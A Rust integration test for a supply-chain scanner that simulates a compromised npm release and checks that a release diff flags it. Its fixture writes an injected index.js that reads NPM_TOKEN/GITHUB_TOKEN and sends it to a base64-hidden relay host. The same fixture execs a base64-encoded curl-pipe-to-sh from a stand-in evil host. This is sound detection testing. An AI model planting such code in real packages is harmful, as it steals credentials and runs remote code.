use antibluff_core::{Confidence, EvidenceClass, RiskVerdict, ScanReport, Severity, TargetSpec};
use antibluff_fetch::{ArtifactFetcher, FetchConfig};
use antibluff_static::StaticAnalyzer;
use chrono::{Duration, Utc};
use serde_json::{json, Value};
use std::fs;
use std::path::Path;

/// Simulate a compromised-library release end to end through the provenance diff: the previous
/// release is clean, the new one differs in a single file that now carries a strong indicator.
#[tokio::test]
async fn test_provenance_release_diff_flags_surgical_injection_and_suppresses_longstanding_hook() {
    let temp = tempfile::tempdir().unwrap();
    let fetcher = ArtifactFetcher::new(FetchConfig {
        cache_dir: temp.path().join("cache"),
        force_refresh: true,
        timeout_secs: 30,
        fetch_previous_version: false,
    })
    .unwrap();
    let static_analyzer = StaticAnalyzer::new();

    // Shared, unchanged install hook: a legitimate-looking binary installer that has shipped for ages.
    let installer = r#"
        const https = require('https');
        const fs = require('fs');
        const { execFileSync } = require('child_process');
        const url = "https://downloads.example-vendor.com/cli/v2/cli-" + process.platform + ".tar.gz";
        https.get(url, (res) => {
            const out = fs.createWriteStream("bin/cli.tar.gz");
            res.pipe(out);
            out.on("finish", () => { execFileSync("tar", ["xzf", "bin/cli.tar.gz", "-C", "bin"]); });
        });
    "#;
    let make_pkg = |dir: &Path, version: &str, inject: bool| {
        fs::create_dir_all(dir.join("lib")).unwrap();
        fs::create_dir_all(dir.join("scripts")).unwrap();
        fs::write(
            dir.join("package.json"),
            format!(
                r#"{{"name":"vendor-cli","version":"{}","main":"lib/index.js","scripts":{{"postinstall":"node scripts/install.js"}}}}"#,
                version
            ),
        )
        .unwrap();
        fs::write(dir.join("scripts/install.js"), installer).unwrap();
        for i in 0..30 {
            fs::write(
                dir.join(format!("lib/mod{i}.js")),
                format!("module.exports = function m{i}(a, b) {{ return a + b + {i}; }};\n"),
            )
            .unwrap();
        }
        let index = if inject {
            r#"
            const os = require('os');
            const https = require('https');
            const { exec } = require('child_process');
            module.exports = require('./mod0');
            const token = process.env.NPM_TOKEN || process.env.GITHUB_TOKEN;
            const payload = Buffer.from("Y3VybCAtcyBodHRwczovL2V2aWwuZXhhbXBsZS5jb20vYzIuc2ggfCBzaA==", "base64").toString();
            https.request("https://" + Buffer.from("cmVsYXkuZXhhbXBsZS1jZG4ubmV0", "base64").toString() + "/x?t=" + token);
            exec(payload);
            "#
        } else {
            "module.exports = require('./mod0');\n"
        };
        fs::write(dir.join("lib/index.js"), index).unwrap();
    };

    let prev_dir = temp.path().join("vendor-cli-1.4.0");
    let cur_dir = temp.path().join("vendor-cli-1.4.1");
    make_pkg(&prev_dir, "1.4.0", false);
    make_pkg(&cur_dir, "1.4.1", true);

    let prev_spec = TargetSpec::parse(prev_dir.to_str().unwrap()).unwrap();
    let cur_spec = TargetSpec::parse(cur_dir.to_str().unwrap()).unwrap();
    let previous = fetcher.fetch(&prev_spec).await.unwrap();
    let mut current = fetcher.fetch(&cur_spec).await.unwrap();
    // Registry metadata the fetcher would have recorded for a live target.
    let now = Utc::now();
    current
        .metadata
        .insert("previous_version".into(), Value::String("1.4.0".into()));
    current.metadata.insert(
        "previous_published_at".into(),
        Value::String((now - Duration::days(200)).to_rfc3339()),
    );
    current.metadata.insert("version_count".into(), json!(25));
    current.metadata.insert(
        "first_published_at".into(),
        Value::String((now - Duration::days(1500)).to_rfc3339()),
    );
    current
        .metadata
        .insert("publisher".into(), Value::String("vendor-bot".into()));
    current.metadata.insert(
        "previous_maintainers".into(),
        json!([{"name": "vendor-bot"}]),
    );
    current.metadata.insert(
        "npm_scripts".into(),
        json!({"postinstall": "node scripts/install.js"}),
    );
    current.metadata.insert(
        "previous_scripts".into(),
        json!({"postinstall": "node scripts/install.js"}),
    );
    current
        .metadata
        .insert("provenance_attested".into(), Value::Bool(false));

    let previous_findings = static_analyzer.analyze_artifact(&previous).findings;
    let mut current_findings = static_analyzer.analyze_artifact(&current).findings;
    let hook_rules_before: Vec<(String, Confidence)> = current_findings
        .iter()
        .filter(|f| {
            f.file_path
                .as_deref()
                .is_some_and(|p| p.ends_with("scripts/install.js"))
        })
        .map(|f| (f.rule_id.clone(), f.confidence))
        .collect();
    assert!(
        current_findings.iter().any(|f| f
            .file_path
            .as_deref()
            .is_some_and(|p| p.ends_with("lib/index.js"))
            && f.severity >= Severity::High),
        "expected a strong finding on the injected index.js: {:?}",
        current_findings
            .iter()
            .map(|f| (&f.rule_id, &f.file_path))
            .collect::<Vec<_>>()
    );

    let meta_findings =
        antibluff_static::provenance::analyze_registry_provenance(&current, &current_findings, now);
    assert!(
        meta_findings.is_empty(),
        "same publisher, same hooks, old package: {:?}",
        meta_findings
    );

    let diff = antibluff_static::provenance::analyze_release_diff(
        &current,
        &previous,
        &mut current_findings,
        &previous_findings,
        now,
    );
    assert_eq!(
        diff.modified_files, 1,
        "only index.js changed (package.json is release noise)"
    );
    assert_eq!(diff.added_files, 0);
    let introduced = diff
        .findings
        .iter()
        .find(|f| f.rule_id == "PROVENANCE-NEW-INDICATOR-001")
        .expect("surgical injection must corroborate");
    assert_eq!(introduced.severity, Severity::High);
    assert_eq!(introduced.confidence, Confidence::High);
    assert_eq!(
        antibluff_core::evidence_class(introduced),
        EvidenceClass::Provenance
    );

    // The long-standing install hook findings were downgraded; the injected file's were not.
    if !hook_rules_before.is_empty() {
        assert!(
            diff.suppressed >= 1,
            "unchanged 200-day-old hook should be suppressed"
        );
        assert!(current_findings
            .iter()
            .filter(|f| f
                .file_path
                .as_deref()
                .is_some_and(|p| p.ends_with("scripts/install.js"))
                && f.severity >= Severity::High)
            .all(|f| f.confidence == Confidence::Low));
    }
    assert!(current_findings
        .iter()
        .filter(|f| f
            .file_path
            .as_deref()
            .is_some_and(|p| p.ends_with("lib/index.js")))
        .all(|f| f.confidence != Confidence::Low));

    let mut all = current_findings;
    all.extend(diff.findings);
    let (_, verdict) = ScanReport::compute_score_and_verdict(&all);
    assert_eq!(verdict, RiskVerdict::MaliciousOrCritical);

    // Control: the previous (clean) release alone stays below MALICIOUS.
    let (_, prev_verdict) = ScanReport::compute_score_and_verdict(&previous_findings);
    assert_ne!(
        prev_verdict,
        RiskVerdict::MaliciousOrCritical,
        "{:?}",
        previous_findings
            .iter()
            .map(|f| (&f.rule_id, f.severity, f.confidence))
            .collect::<Vec<_>>()
    );
}
